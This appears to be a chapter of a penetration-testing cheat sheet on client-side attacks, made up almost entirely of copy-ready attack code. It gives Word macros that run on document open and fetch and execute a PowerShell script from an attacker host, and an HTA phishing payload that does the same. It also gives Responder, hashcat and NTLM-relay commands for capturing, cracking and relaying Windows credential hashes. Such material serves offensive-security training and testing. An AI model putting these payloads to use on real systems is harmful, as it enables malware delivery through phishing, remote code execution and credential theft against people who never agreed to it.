# 08 — Client-Side Attacks

[← Back to index](README.md)

## 8.1 Malicious Documents — Macro Payload

```vba
' Word macro payload (VBA)
' Insert -> Module -> paste:
Sub AutoOpen()
    Shell "powershell -ep bypass -c IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/shell.ps1')"
End Sub

' Or using WScript.Shell
Sub AutoOpen()
    Dim ws As Object
    Set ws = CreateObject("WScript.Shell")
    ws.Run "cmd /c powershell -ep bypass -w hidden -c IEX(iwr -useb 'http://ATTACKER/shell.ps1')"
End Sub
```

## 8.2 HTA File Attack

```bash
# HTA file — runs VBScript/JScript in Windows
cat > payload.hta << 'EOF'
<html>
<head><script language='VBScript'>
Set ws = CreateObject("WScript.Shell")
ws.Run "cmd /c powershell -ep bypass -c IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/shell.ps1')"
self.close
</script></head>
<body></body>
</html>
EOF

# Host and deliver via email/phishing link
python3 -m http.server 80
```

## 8.3 Capturing Credentials — Responder

```bash
# Responder — capture NTLMv2 hashes via LLMNR/NBT-NS poisoning
sudo responder -I eth0 -rdwv

# View captured hashes
ls /usr/share/responder/logs/
cat /usr/share/responder/logs/SMB-NTLMv2-*.txt

# Crack with hashcat
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt

# NTLM relay (when SMB signing disabled)
impacket-ntlmrelayx -tf targets.txt -smb2support
sudo responder -I eth0 -rdwv
```

---

[← Prev: 07 — SQL Injection](07-sql-injection.md) | [Next: 09 — File Transfers →](09-file-transfers.md)
